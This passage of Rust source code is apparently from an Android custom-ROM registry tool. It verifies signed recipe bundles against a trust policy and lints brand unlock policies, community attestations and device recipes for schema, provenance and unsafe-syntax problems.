            return Err(RegistryError::ReplayOrExpired(format!(
                "bundle_version {} is below policy minimum {}",
                bundle.bundle_version, policy.min_bundle_version
            )));
        }
        if let Some(min_issued) = &policy.min_issued_at_utc {
            let min_ts = parse_rfc3339_utc(min_issued).map_err(|msg| {
                RegistryError::InvalidBundle(format!("invalid policy min_issued_at_utc: {msg}"))
            })?;
            let issued_ts = parse_rfc3339_utc(&bundle.issued_at)?;
            if issued_ts < min_ts {
                return Err(RegistryError::ReplayOrExpired(format!(
                    "bundle issued_at '{}' precedes policy floor '{}'",
                    bundle.issued_at, min_issued
                )));
            }
        }
        if let (Some(now_utc), Some(exp_utc)) = (&policy.current_time_utc, &bundle.expires_at) {
            let now_ts = parse_rfc3339_utc(now_utc).map_err(|msg| {
                RegistryError::InvalidBundle(format!("invalid policy current_time_utc: {msg}"))
            })?;
            let exp_ts = parse_rfc3339_utc(exp_utc)?;
            if exp_ts < now_ts {
                return Err(RegistryError::ReplayOrExpired(format!(
                    "bundle expired at '{exp_utc}' (current UTC '{now_utc}')"
                )));
            }
        } else if let Some(exp_utc) = &bundle.expires_at {
            return Err(RegistryError::ReplayOrExpired(format!(
                "bundle declares expires_at '{exp_utc}' but policy current_time_utc is missing"
            )));
        }

        let registry = Self::verify_signed_bundle_with_tier(&bundle, &vk, Some(trust_tier))?;
        Ok((registry, trust_tier))
    }

    /// Inspects a signed registry bundle under `policy`, failing closed on untrusted/tampered bundles
    /// or unsupported breaking schema format versions before reporting GA compatibility statistics.
    pub fn inspect_signed_bundle_compatibility(
        bundle_json: &str,
        supplied_key_hex: Option<&str>,
        policy: &RegistryTrustPolicy,
    ) -> Result<RegistryCompatibilityReport, RegistryError> {
        let (registry, trust_tier) =
            Self::from_signed_bundle_with_policy(bundle_json, supplied_key_hex, policy)?;
        let versioned_recipes_count = registry
            .recipes()
            .iter()
            .filter(|recipe| recipe.format_version.is_some())
            .count();
        let legacy_unversioned_recipes_count = registry
            .recipes()
            .len()
            .saturating_sub(versioned_recipes_count);
        let experimental_recipes_count = registry
            .recipes()
            .iter()
            .filter(|recipe| recipe.hardware_attestation.experimental)
            .count();
        let attested_recipes_count = registry
            .recipes()
            .iter()
            .filter(|recipe| recipe.hardware_attestation.hardware_attested)
            .count();
        let key_id = registry.key_id().unwrap_or_default().to_string();
        let bundle_version = registry.bundle_version().unwrap_or(1);

        Ok(RegistryCompatibilityReport {
            bundle_schema_version: REGISTRY_BUNDLE_SCHEMA_VERSION.to_string(),
            bundle_version,
            key_id,
            trust_tier,
            supported_format_major: STABLE_REGISTRY_FORMAT_MAJOR,
            stable_format_version: STABLE_REGISTRY_FORMAT_VERSION.to_string(),
            recipes_count: registry.recipes().len(),
            versioned_recipes_count,
            legacy_unversioned_recipes_count,
            experimental_recipes_count,
            attested_recipes_count,
            backwards_compatible: true,
            summary: format!(
                "Verified {REGISTRY_BUNDLE_SCHEMA_VERSION} bundle v{bundle_version} ({} recipes: {versioned_recipes_count} tagged v1.x, {legacy_unversioned_recipes_count} legacy-compatible, {attested_recipes_count} hardware-attested).",
                registry.recipes().len()
            ),
        })
    }

    /// Returns the trust status of this registry instance.
    pub fn signature_status(&self) -> SignatureStatus {
        self.signature_status
    }

    /// Returns the provenance tier (`PinnedProductionKey` vs `CustomKeyUnpinned`) when loaded via policy.
    pub fn trust_tier(&self) -> Option<TrustTier> {
        self.trust_tier
    }

    /// Returns the signing key identifier if loaded from a signed bundle.
    pub fn key_id(&self) -> Option<&str> {
        self.key_id.as_deref()
    }

    /// Returns the bundle issuance timestamp if loaded from a signed bundle.
    pub fn issued_at(&self) -> Option<&str> {
        self.issued_at.as_deref()
    }

    /// Returns the monotonic bundle version if loaded from a signed bundle.
    pub fn bundle_version(&self) -> Option<u64> {
        self.bundle_version
    }

    /// Returns the optional RFC 3339 UTC expiration timestamp if present on the bundle.
    pub fn expires_at(&self) -> Option<&str> {
        self.expires_at.as_deref()
    }

    /// Returns the loaded recipes slice (empty unless verified).
    pub fn recipes(&self) -> &[DeviceRecipe] {
        &self.recipes
    }

    /// Returns the verified brand unlock policies slice (empty unless verified).
    pub fn brand_policies(&self) -> &[BrandUnlockPolicy] {
        if self.signature_status != SignatureStatus::Verified {
            return &[];
        }
        &self.brand_policies
    }

    /// Finds an exact recipe match for `codename`, `model`, and optional `sku`.
    ///
    /// Always returns `None` when [`SignatureStatus::Verified`] is not held.
    pub fn find_matching(
        &self,
        codename: &str,
        model: &str,
        sku: Option<&str>,
    ) -> Option<&DeviceRecipe> {
        if self.signature_status != SignatureStatus::Verified {
            return None;
        }
        if codename.trim().is_empty() || model.trim().is_empty() {
            return None;
        }

        self.recipes.iter().find(|recipe| {
            recipe.codename == codename
                && recipe.models.iter().any(|allowed| allowed == model)
                && sku_matches(&recipe.skus, sku)
        })
    }
}

/// Summary of signature verification and GA `1.x.y` format compatibility for a [`SignedRegistryBundle`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RegistryCompatibilityReport {
    pub bundle_schema_version: String,
    pub bundle_version: u64,
    pub key_id: String,
    pub trust_tier: TrustTier,
    pub supported_format_major: u64,
    pub stable_format_version: String,
    pub recipes_count: usize,
    pub versioned_recipes_count: usize,
    pub legacy_unversioned_recipes_count: usize,
    pub experimental_recipes_count: usize,
    pub attested_recipes_count: usize,
    pub backwards_compatible: bool,
    pub summary: String,
}

/// Validates a standalone device recipe JSON document against the frozen `v1.0` schema rules.
pub fn parse_stable_recipe_json(recipe_json: &str) -> Result<DeviceRecipe, RegistryError> {
    let recipe: DeviceRecipe = serde_json::from_str(recipe_json)
        .map_err(|err| RegistryError::InvalidRecipe(format!("invalid recipe JSON: {err}")))?;
    recipe.validate()?;
    Ok(recipe)
}

/// Parses and enforces `MAJOR.MINOR.PATCH` stable registry format compatibility (`major == 1`).
pub fn parse_stable_format_version(raw: &str) -> Result<(u64, u64, u64), RegistryError> {
    let parts: Vec<&str> = raw.split('.').collect();
    if parts.len() != 3
        || parts.iter().any(|p| {
            p.is_empty()
                || !p.bytes().all(|b| b.is_ascii_digit())
                || (p.len() > 1 && p.starts_with('0'))
        })
    {
        return Err(RegistryError::UnsupportedSchemaFormat(raw.to_string()));
    }
    let major = parts[0]
        .parse::<u64>()
        .map_err(|_| RegistryError::UnsupportedSchemaFormat(raw.to_string()))?;
    let minor = parts[1]
        .parse::<u64>()
        .map_err(|_| RegistryError::UnsupportedSchemaFormat(raw.to_string()))?;
    let patch = parts[2]
        .parse::<u64>()
        .map_err(|_| RegistryError::UnsupportedSchemaFormat(raw.to_string()))?;
    if major != STABLE_REGISTRY_FORMAT_MAJOR {
        return Err(RegistryError::UnsupportedSchemaFormat(raw.to_string()));
    }
    Ok((major, minor, patch))
}

/// Validates bundle/manifest metadata (`key_id`, UTC RFC 3339 `issued_at`/`expires_at`, monotonic version).
pub fn validate_signing_metadata(
    key_id: &str,
    issued_at: &str,
    monotonic_version: u64,
    expires_at: Option<&str>,
) -> Result<(), RegistryError> {
    validate_bundle_metadata(key_id, issued_at, monotonic_version, expires_at)
}

/// Parses a strict UTC RFC 3339 timestamp (`YYYY-MM-DDTHH:MM:SSZ`) into calendar components.
pub fn parse_rfc3339_utc_components(raw: &str) -> Result<(u16, u8, u8, u8, u8, u8), RegistryError> {
    parse_rfc3339_utc(raw)
}

/// Validates a slice of device recipes and rejects duplicate codenames.
pub fn validate_recipe_collection(recipes: &[DeviceRecipe]) -> Result<(), RegistryError> {
    let mut seen_codenames = BTreeSet::new();
    for recipe in recipes {
        recipe.validate()?;
        if !seen_codenames.insert(recipe.codename.as_str()) {
            return Err(RegistryError::InvalidRecipe(format!(
                "duplicate recipe codename '{}'",
                recipe.codename
            )));
        }
    }
    Ok(())
}

/// Parses and validates a standalone [`BrandUnlockPolicy`] JSON document.
pub fn parse_brand_unlock_policy_json(raw: &str) -> Result<BrandUnlockPolicy, RegistryError> {
    let value: serde_json::Value = serde_json::from_str(raw)
        .map_err(|err| RegistryError::InvalidBrandPolicy(format!("invalid policy JSON: {err}")))?;
    let violations = lint_brand_policy_value(&value);
    let policy: BrandUnlockPolicy = serde_json::from_value(value).map_err(|err| {
        RegistryError::InvalidBrandPolicy(format!("invalid brand policy schema: {err}"))
    })?;
    if let Some(fv) = &policy.format_version {
        parse_stable_format_version(fv)?;
    }
    if !violations.is_empty() {
        let joined = violations
            .iter()
            .map(ToString::to_string)
            .collect::<Vec<_>>()
            .join("; ");
        return Err(RegistryError::InvalidBrandPolicy(joined));
    }
    Ok(policy)
}

/// Validates a slice of [`BrandUnlockPolicy`] entries and rejects duplicate `brand` keys.
pub fn validate_brand_policies(policies: &[BrandUnlockPolicy]) -> Result<(), RegistryError> {
    let mut seen = BTreeSet::new();
    for policy in policies {
        policy.validate()?;
        let normalized = policy.brand.trim().to_ascii_lowercase();
        if !seen.insert(normalized) {
            return Err(RegistryError::InvalidBrandPolicy(format!(
                "duplicate brand unlock policy '{}'",
                policy.brand
            )));
        }
    }
    Ok(())
}

const BUNDLED_BRAND_POLICY_JSONS: &[(&str, &str)] = &[
    ("asus", include_str!("../../../registry/brands/asus.json")),
    (
        "huawei",
        include_str!("../../../registry/brands/huawei.json"),
    ),
    (
        "realme",
        include_str!("../../../registry/brands/realme.json"),
    ),
    (
        "samsung",
        include_str!("../../../registry/brands/samsung.json"),
    ),
    ("vivo", include_str!("../../../registry/brands/vivo.json")),
    (
        "xiaomi",
        include_str!("../../../registry/brands/xiaomi.json"),
    ),
];

/// Parses and validates all compiled-in brand unlock policies under `registry/brands/`.
///
/// Embedded brand policies are informational provenance/policy baselines (never device recipes)
/// and never grant `Verdict::Supported`. In test builds, any parse/lint failure panics loudly
/// rather than returning an incomplete set.
pub fn bundled_brand_unlock_policies() -> Vec<BrandUnlockPolicy> {
    let mut policies = Vec::with_capacity(BUNDLED_BRAND_POLICY_JSONS.len());
    for (name, raw) in BUNDLED_BRAND_POLICY_JSONS {
        match parse_brand_unlock_policy_json(raw) {
            Ok(policy) => policies.push(policy),
            Err(_err) => {
                #[cfg(test)]
                panic!("embedded brand unlock policy '{name}' failed validation: {_err}");
                #[cfg(not(test))]
                debug_assert!(
                    false,
                    "embedded brand unlock policy '{name}' failed validation: {_err}"
                );
            }
        }
    }
    policies
}

/// Lints a raw [`serde_json::Value`] representing a [`BrandUnlockPolicy`].
pub fn lint_brand_policy_value(value: &serde_json::Value) -> Vec<RecipeLintViolation> {
    let mut violations = Vec::new();
    let Some(obj) = value.as_object() else {
        violations.push(RecipeLintViolation {
            code: "INVALID_TYPE".to_string(),
            field: "$".to_string(),
            message: "brand unlock policy must be a JSON object".to_string(),
        });
        return violations;
    };

    if let Some(fv) = obj.get("format_version").and_then(|v| v.as_str()) {
        if parse_stable_format_version(fv).is_err() {
            violations.push(RecipeLintViolation {
                code: "UNSUPPORTED_SCHEMA_FORMAT".to_string(),
                field: "format_version".to_string(),
                message: format!("unsupported format_version '{fv}' (expected 1.x.y)"),
            });
        }
    }

    match obj.get("brand").and_then(|v| v.as_str()) {
        Some(brand) if is_valid_brand_ident(brand) => {}
        Some(brand) => violations.push(RecipeLintViolation {
            code: "INVALID_BRAND".to_string(),
            field: "brand".to_string(),
            message: format!("brand '{brand}' must match [A-Za-z0-9._-]+ without shell syntax"),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "brand".to_string(),
            message: "brand field is required and must be a string".to_string(),
        }),
    }

    check_non_empty_machine_string(
        obj.get("display_name"),
        "display_name",
        false,
        &mut violations,
    );

    match obj.get("unlock_method").and_then(|v| v.as_str()) {
        Some(method) if is_valid_unlock_method_ident(method) => {}
        Some(method) => violations.push(RecipeLintViolation {
            code: "INVALID_UNLOCK_METHOD".to_string(),
            field: "unlock_method".to_string(),
            message: format!(
                "unlock_method '{method}' must be a snake_case identifier [a-z0-9_-]+"
            ),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "unlock_method".to_string(),
            message: "unlock_method field is required".to_string(),
        }),
    }

    if let Some(status_val) = obj.get("status") {
        if serde_json::from_value::<BrandPolicyStatus>(status_val.clone()).is_err() {
            violations.push(RecipeLintViolation {
                code: "INVALID_STATUS".to_string(),
                field: "status".to_string(),
                message: "status must be one of allowed, restricted_approval, discontinued, never_supported".to_string(),
            });
        }
    } else {
        violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "status".to_string(),
            message: "status field is required".to_string(),
        });
    }

    check_non_empty_prose_string(obj.get("summary"), "summary", true, &mut violations);
    if let Some(scope) = obj.get("os_scope").filter(|v| !v.is_null()) {
        check_non_empty_prose_string(Some(scope), "os_scope", true, &mut violations);
    }
    if let Some(notes) = obj.get("notes") {
        check_non_empty_prose_string(Some(notes), "notes", false, &mut violations);
    }

    check_string_array_machine(obj.get("aliases"), "aliases", &mut violations);
    check_string_array_machine(
        obj.get("carrier_restrictions"),
        "carrier_restrictions",
        &mut violations,
    );
    check_string_array_prose(obj.get("prerequisites"), "prerequisites", &mut violations);

    match obj.get("provenance").and_then(|v| v.as_array()) {
        Some(entries) if !entries.is_empty() => {
            for (idx, entry) in entries.iter().enumerate() {
                let prefix = format!("provenance[{idx}]");
                let Some(pobj) = entry.as_object() else {
                    violations.push(RecipeLintViolation {
                        code: "INVALID_PROVENANCE".to_string(),
                        field: prefix,
                        message: "provenance entry must be an object".to_string(),
                    });
                    continue;
                };
                match pobj.get("source_url").and_then(|v| v.as_str()) {
                    Some(url) if is_valid_https_url(url) => {}
                    Some(url) => violations.push(RecipeLintViolation {
                        code: "INVALID_PROVENANCE_URL".to_string(),
                        field: format!("{prefix}.source_url"),
                        message: format!("source_url '{url}' must be a valid https:// URL"),
                    }),
                    None => violations.push(RecipeLintViolation {
                        code: "MISSING_PROVENANCE_URL".to_string(),
                        field: format!("{prefix}.source_url"),
                        message: "provenance entry requires https:// source_url".to_string(),
                    }),
                }
                match pobj.get("retrieved_at").and_then(|v| v.as_str()) {
                    Some(date) if is_valid_iso_date_yyyy_mm_dd(date) => {}
                    Some(date) => violations.push(RecipeLintViolation {
                        code: "INVALID_PROVENANCE_DATE".to_string(),
                        field: format!("{prefix}.retrieved_at"),
                        message: format!(
                            "retrieved_at '{date}' must be a valid YYYY-MM-DD calendar date"
                        ),
                    }),
                    None => violations.push(RecipeLintViolation {
                        code: "MISSING_PROVENANCE_DATE".to_string(),
                        field: format!("{prefix}.retrieved_at"),
                        message: "provenance entry requires YYYY-MM-DD retrieved_at date"
                            .to_string(),
                    }),
                }
                if let Some(fact) = pobj.get("fact").filter(|v| !v.is_null()) {
                    check_non_empty_prose_string(
                        Some(fact),
                        &format!("{prefix}.fact"),
                        true,
                        &mut violations,
                    );
                }
                if let Some(note) = pobj.get("retrieval_note").filter(|v| !v.is_null()) {
                    check_non_empty_prose_string(
                        Some(note),
                        &format!("{prefix}.retrieval_note"),
                        true,
                        &mut violations,
                    );
                }
            }
        }
        _ => violations.push(RecipeLintViolation {
            code: "MISSING_PROVENANCE".to_string(),
            field: "provenance".to_string(),
            message: "provenance must be a non-empty array of {source_url, retrieved_at} records"
                .to_string(),
        }),
    }

    violations
}

/// Lints a structured `provenance` array (`{fact, source_url https://, retrieved_at YYYY-MM-DD}`).
/// Shared shape with brand-policy provenance; used by [`lint_attestation_value`].
fn check_provenance_array(
    val: Option<&serde_json::Value>,
    violations: &mut Vec<RecipeLintViolation>,
) {
    match val.and_then(|v| v.as_array()) {
        Some(entries) if !entries.is_empty() => {
            for (idx, entry) in entries.iter().enumerate() {
                let prefix = format!("provenance[{idx}]");
                let Some(pobj) = entry.as_object() else {
                    violations.push(RecipeLintViolation {
                        code: "INVALID_PROVENANCE".to_string(),
                        field: prefix,
                        message: "provenance entry must be an object".to_string(),
                    });
                    continue;
                };
                check_non_empty_prose_string(
                    pobj.get("fact").filter(|v| !v.is_null()),
                    &format!("{prefix}.fact"),
                    true,
                    violations,
                );
                match pobj.get("source_url").and_then(|v| v.as_str()) {
                    Some(url) if is_valid_https_url(url) => {}
                    Some(url) => violations.push(RecipeLintViolation {
                        code: "INVALID_PROVENANCE_URL".to_string(),
                        field: format!("{prefix}.source_url"),
                        message: format!("source_url '{url}' must be a valid https:// URL"),
                    }),
                    None => violations.push(RecipeLintViolation {
                        code: "MISSING_PROVENANCE_URL".to_string(),
                        field: format!("{prefix}.source_url"),
                        message: "provenance entry requires https:// source_url".to_string(),
                    }),
                }
                match pobj.get("retrieved_at").and_then(|v| v.as_str()) {
                    Some(date) if is_valid_iso_date_yyyy_mm_dd(date) => {}
                    Some(date) => violations.push(RecipeLintViolation {
                        code: "INVALID_PROVENANCE_DATE".to_string(),
                        field: format!("{prefix}.retrieved_at"),
                        message: format!(
                            "retrieved_at '{date}' must be a valid YYYY-MM-DD calendar date"
                        ),
                    }),
                    None => violations.push(RecipeLintViolation {
                        code: "MISSING_PROVENANCE_DATE".to_string(),
                        field: format!("{prefix}.retrieved_at"),
                        message: "provenance entry requires YYYY-MM-DD retrieved_at date"
                            .to_string(),
                    }),
                }
                if let Some(note) = pobj.get("retrieval_note").filter(|v| !v.is_null()) {
                    check_non_empty_prose_string(
                        Some(note),
                        &format!("{prefix}.retrieval_note"),
                        true,
                        violations,
                    );
                }
            }
        }
        _ => violations.push(RecipeLintViolation {
            code: "MISSING_PROVENANCE".to_string(),
            field: "provenance".to_string(),
            message: "provenance must be a non-empty array of {source_url, retrieved_at} records"
                .to_string(),
        }),
    }
}

/// Lints a raw [`serde_json::Value`] representing a [`CommunityAttestation`] (`ADR 0015`).
/// Attestations are unsigned review-queue records: linting never grants trust.
pub fn lint_attestation_value(value: &serde_json::Value) -> Vec<RecipeLintViolation> {
    let mut violations = Vec::new();
    let Some(obj) = value.as_object() else {
        violations.push(RecipeLintViolation {
            code: "INVALID_TYPE".to_string(),
            field: "$".to_string(),
            message: "community attestation must be a JSON object".to_string(),
        });
        return violations;
    };

    if let Some(fv) = obj.get("format_version").and_then(|v| v.as_str()) {
        if parse_stable_format_version(fv).is_err() {
            violations.push(RecipeLintViolation {
                code: "UNSUPPORTED_SCHEMA_FORMAT".to_string(),
                field: "format_version".to_string(),
                message: format!("unsupported format_version '{fv}' (expected 1.x.y)"),
            });
        }
    }

    match obj.get("attestation_id").and_then(|v| v.as_str()) {
        Some(id) if is_valid_codename(id) => {}
        Some(id) => violations.push(RecipeLintViolation {
            code: "INVALID_ATTESTATION_ID".to_string(),
            field: "attestation_id".to_string(),
            message: format!(
                "attestation_id '{id}' must match [A-Za-z0-9._-]+ without shell syntax"
            ),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "attestation_id".to_string(),
            message: "attestation_id field is required and must be a string".to_string(),
        }),
    }

    check_non_empty_machine_string(obj.get("attester"), "attester", true, &mut violations);
    check_non_empty_machine_string(
        obj.get("attester_key_id").filter(|v| !v.is_null()),
        "attester_key_id",
        false,
        &mut violations,
    );

    match obj.get("codename").and_then(|v| v.as_str()) {
        Some(codename) if is_valid_codename(codename) => {}
        Some(codename) => violations.push(RecipeLintViolation {
            code: "INVALID_CODENAME".to_string(),
            field: "codename".to_string(),
            message: format!(
                "codename '{codename}' must match [A-Za-z0-9._-]+ without shell syntax"
            ),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "codename".to_string(),
            message: "codename field is required and must be a string".to_string(),
        }),
    }

    check_non_empty_machine_string(obj.get("model"), "model", true, &mut violations);
    check_non_empty_machine_string(
        obj.get("sku").filter(|v| !v.is_null()),
        "sku",
        false,
        &mut violations,
    );
    check_non_empty_machine_string(obj.get("rom_project"), "rom_project", true, &mut violations);
    check_non_empty_machine_string(obj.get("rom_version"), "rom_version", true, &mut violations);

    match obj.get("rom_sha256").and_then(|v| v.as_str()) {
        Some(digest) if is_valid_sha256_hex(digest) => {}
        Some(digest) => violations.push(RecipeLintViolation {
            code: "INVALID_SHA256".to_string(),
            field: "rom_sha256".to_string(),
            message: format!("rom_sha256 '{digest}' must be 64 lowercase hex chars"),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "rom_sha256".to_string(),
            message: "rom_sha256 field is required and must be a string".to_string(),
        }),
    }

    match obj.get("outcome") {
        Some(outcome_val) => {
            if serde_json::from_value::<AttestationOutcome>(outcome_val.clone()).is_err() {
                violations.push(RecipeLintViolation {
                    code: "INVALID_OUTCOME".to_string(),
                    field: "outcome".to_string(),
                    message: "outcome must be one of install_succeeded, restore_succeeded, \
                     boot_failed, install_failed_recovered"
                        .to_string(),
                });
            }
        }
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "outcome".to_string(),
            message: "outcome field is required".to_string(),
        }),
    }

    match obj.get("tested_units").and_then(|v| v.as_u64()) {
        Some(0) => violations.push(RecipeLintViolation {
            code: "TESTED_UNITS_REQUIRED".to_string(),
            field: "tested_units".to_string(),
            message: "tested_units must be >= 1 for a community attestation".to_string(),
        }),
        Some(_) => {}
        None => {
            if obj.get("tested_units").is_some() {
                violations.push(RecipeLintViolation {
                    code: "INVALID_TESTED_UNITS".to_string(),
                    field: "tested_units".to_string(),
                    message: "tested_units must be a non-negative integer".to_string(),
                });
            } else {
                violations.push(RecipeLintViolation {
                    code: "MISSING_FIELD".to_string(),
                    field: "tested_units".to_string(),
                    message: "tested_units field is required".to_string(),
                });
            }
        }
    }

    check_non_empty_machine_string(
        obj.get("android_version").filter(|v| !v.is_null()),
        "android_version",
        false,
        &mut violations,
    );

    match obj.get("attested_at").and_then(|v| v.as_str()) {
        Some(date) if is_valid_iso_date_yyyy_mm_dd(date) => {}
        Some(date) => violations.push(RecipeLintViolation {
            code: "INVALID_ATTESTED_AT".to_string(),
            field: "attested_at".to_string(),
            message: format!("attested_at '{date}' must be a valid YYYY-MM-DD calendar date"),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "attested_at".to_string(),
            message: "attested_at field is required and must be a YYYY-MM-DD date".to_string(),
        }),
    }

    if let Some(notes) = obj.get("notes") {
        check_non_empty_prose_string(Some(notes), "notes", false, &mut violations);
    }

    check_provenance_array(obj.get("provenance"), &mut violations);

    violations
}

/// Lints a raw [`serde_json::Value`] device recipe against S8, S11, experimental-by-default,
/// provenance (`https://` URL + `YYYY-MM-DD` date in `hardware_attestation.notes`), and schema invariants.
pub fn lint_recipe_value(value: &serde_json::Value) -> Vec<RecipeLintViolation> {
    let mut violations = Vec::new();
    let Some(obj) = value.as_object() else {
        violations.push(RecipeLintViolation {
            code: "INVALID_TYPE".to_string(),
            field: "$".to_string(),
            message: "device recipe must be a JSON object".to_string(),
        });
        return violations;
    };

    if let Some(fv) = obj.get("format_version").and_then(|v| v.as_str()) {
        if parse_stable_format_version(fv).is_err() {
            violations.push(RecipeLintViolation {
                code: "UNSUPPORTED_SCHEMA_FORMAT".to_string(),
                field: "format_version".to_string(),
                message: format!("unsupported format_version '{fv}' (expected 1.x.y)"),
            });
        }
    }

    match obj.get("codename").and_then(|v| v.as_str()) {
        Some(codename) if is_valid_codename(codename) => {}
        Some(codename) => violations.push(RecipeLintViolation {
            code: "INVALID_IDENTIFIER".to_string(),
            field: "codename".to_string(),
            message: format!(
                "codename '{codename}' must be non-empty [A-Za-z0-9._-]+ without '..'"
            ),
        }),
        None => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: "codename".to_string(),
            message: "codename is required".to_string(),
        }),
    }

    check_string_array_machine_non_empty(obj.get("models"), "models", &mut violations);
    check_string_array_machine(obj.get("skus"), "skus", &mut violations);

    if let Some(roms) = obj.get("roms").and_then(|v| v.as_array()) {
        for (rom_idx, rom) in roms.iter().enumerate() {
            let prefix = format!("roms[{rom_idx}]");
            let Some(rom_obj) = rom.as_object() else {
                violations.push(RecipeLintViolation {
                    code: "INVALID_TYPE".to_string(),
                    field: prefix,
                    message: "ROM entry must be an object".to_string(),
                });
                continue;
            };
            check_non_empty_machine_string(
                rom_obj.get("project"),
                &format!("{prefix}.project"),
                true,
                &mut violations,
            );
            check_non_empty_machine_string(
                rom_obj.get("version"),
                &format!("{prefix}.version"),
                true,
                &mut violations,
            );
            if let Some(archive_name) = rom_obj
                .get("archive_filename")
                .filter(|v| !v.is_null())
                .and_then(|v| v.as_str())
            {
                if !is_safe_image_filename(archive_name) {
                    violations.push(RecipeLintViolation {
                        code: "INVALID_FILENAME".to_string(),
                        field: format!("{prefix}.archive_filename"),
                        message: format!("unsafe archive_filename '{archive_name}'"),
                    });
                }
            }
            if let Some(parts) = rom_obj.get("boot_partitions").and_then(|v| v.as_array()) {
                check_partition_array_lint(
                    parts,
                    &format!("{prefix}.boot_partitions"),
                    &mut violations,
                );
            }
        }
    }

    if let Some(stock) = obj.get("stock_restore").filter(|v| !v.is_null()) {
        if let Some(stock_obj) = stock.as_object() {
            check_non_empty_machine_string(
                stock_obj.get("version"),
                "stock_restore.version",
                true,
                &mut violations,
            );
            if let Some(slot) = stock_obj
                .get("target_slot")
                .filter(|v| !v.is_null())
                .and_then(|v| v.as_str())
            {
                if slot != "a" && slot != "b" {
                    violations.push(RecipeLintViolation {
                        code: "INVALID_SLOT".to_string(),
                        field: "stock_restore.target_slot".to_string(),
                        message: format!("target_slot must be 'a' or 'b', got '{slot}'"),
                    });
                }
            }
            if let Some(parts) = stock_obj.get("partitions").and_then(|v| v.as_array()) {
                check_partition_array_lint(parts, "stock_restore.partitions", &mut violations);
            }
        }
    }

    if let Some(vc) = obj.get("variant_constraints").and_then(|v| v.as_object()) {
        check_string_array_machine(
            vc.get("blocked_carriers"),
            "variant_constraints.blocked_carriers",
            &mut violations,
        );
        check_string_array_machine(
            vc.get("allowed_regions"),
            "variant_constraints.allowed_regions",
            &mut violations,
        );
        check_string_array_machine(
            vc.get("blocked_project_ids"),
            "variant_constraints.blocked_project_ids",
            &mut violations,
        );
    }

    if let Some(policy_obj) = obj.get("unlock_policy").and_then(|v| v.as_object()) {
        if let Some(reason) = policy_obj.get("reason") {
            check_non_empty_prose_string(
                Some(reason),
                "unlock_policy.reason",
                true,
                &mut violations,
            );
        }
    }

    match obj.get("hardware_attestation").and_then(|v| v.as_object()) {
        Some(att) => {
            let hardware_attested = att
                .get("hardware_attested")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let tested_units = att
                .get("tested_units")
                .and_then(|v| v.as_u64())
                .unwrap_or(0);
            let experimental_opt = att.get("experimental").and_then(|v| v.as_bool());

            if (!hardware_attested || tested_units == 0) && experimental_opt != Some(true) {
                violations.push(RecipeLintViolation {
                    code: "EXPERIMENTAL_REQUIRED".to_string(),
                    field: "hardware_attestation.experimental".to_string(),
                    message: "experimental: true is required whenever !hardware_attested || tested_units == 0".to_string(),
                });
            }

            let notes = att.get("notes").and_then(|v| v.as_str()).unwrap_or("");
            if let Some(tok) = find_shell_injection_in_prose(notes) {
                violations.push(RecipeLintViolation {
                    code: "SHELL_SYNTAX".to_string(),
                    field: "hardware_attestation.notes".to_string(),
                    message: format!("disallowed shell/script syntax ({tok}) in notes"),
                });
            }
            if !contains_https_url(notes) {
                violations.push(RecipeLintViolation {
                    code: "MISSING_PROVENANCE_URL".to_string(),
                    field: "hardware_attestation.notes".to_string(),
                    message: "hardware_attestation.notes must include at least one primary https:// source URL".to_string(),
                });
            }
            if !contains_iso_date_yyyy_mm_dd(notes) {
                violations.push(RecipeLintViolation {
                    code: "MISSING_PROVENANCE_DATE".to_string(),
                    field: "hardware_attestation.notes".to_string(),
                    message:
                        "hardware_attestation.notes must include a valid YYYY-MM-DD retrieval date"
                            .to_string(),
                });
            }
        }
        None => {
            violations.push(RecipeLintViolation {
                code: "EXPERIMENTAL_REQUIRED".to_string(),
                field: "hardware_attestation.experimental".to_string(),
                message: "hardware_attestation block with experimental: true and provenance notes is required".to_string(),
            });
            violations.push(RecipeLintViolation {
                code: "MISSING_PROVENANCE_URL".to_string(),
                field: "hardware_attestation.notes".to_string(),
                message: "hardware_attestation.notes must include at least one primary https:// source URL".to_string(),
            });
            violations.push(RecipeLintViolation {
                code: "MISSING_PROVENANCE_DATE".to_string(),
                field: "hardware_attestation.notes".to_string(),
                message:
                    "hardware_attestation.notes must include a valid YYYY-MM-DD retrieval date"
                        .to_string(),
            });
        }
    }

    match serde_json::from_value::<DeviceRecipe>(value.clone()) {
        Ok(recipe) => {
            if let Err(err) = recipe.validate() {
                let already_reported = match &err {
                    RegistryError::UnsupportedSchemaFormat(_) => violations
                        .iter()
                        .any(|v| v.code == "UNSUPPORTED_SCHEMA_FORMAT"),
                    _ => false,
                };
                if !already_reported {
                    violations.push(RecipeLintViolation {
                        code: "SCHEMA_VALIDATION".to_string(),
                        field: "$".to_string(),
                        message: err.to_string(),
                    });
                }
            }
        }
        Err(err) => {
            violations.push(RecipeLintViolation {
                code: "SCHEMA_DESERIALIZE".to_string(),
                field: "$".to_string(),
                message: format!("recipe does not match DeviceRecipe schema: {err}"),
            });
        }
    }

    violations
}

/// Validates and parses a raw recipe [`serde_json::Value`] under both [`DeviceRecipe::validate`]
/// and full Phase B lint rules (`S8`, `S11`, `experimental`, and provenance).
pub fn validate_recipe_lint(value: &serde_json::Value) -> Result<DeviceRecipe, RegistryError> {
    let violations = lint_recipe_value(value);
    let parsed_res = serde_json::from_value::<DeviceRecipe>(value.clone());
    if let Ok(ref recipe) = parsed_res {
        if let Some(fv) = &recipe.format_version {
            parse_stable_format_version(fv)?;
        }
    }
    if !violations.is_empty() {
        let joined = violations
            .iter()
            .map(ToString::to_string)
            .collect::<Vec<_>>()
            .join("; ");
        return Err(RegistryError::InvalidRecipe(joined));
    }
    let recipe = parsed_res.map_err(|err| {
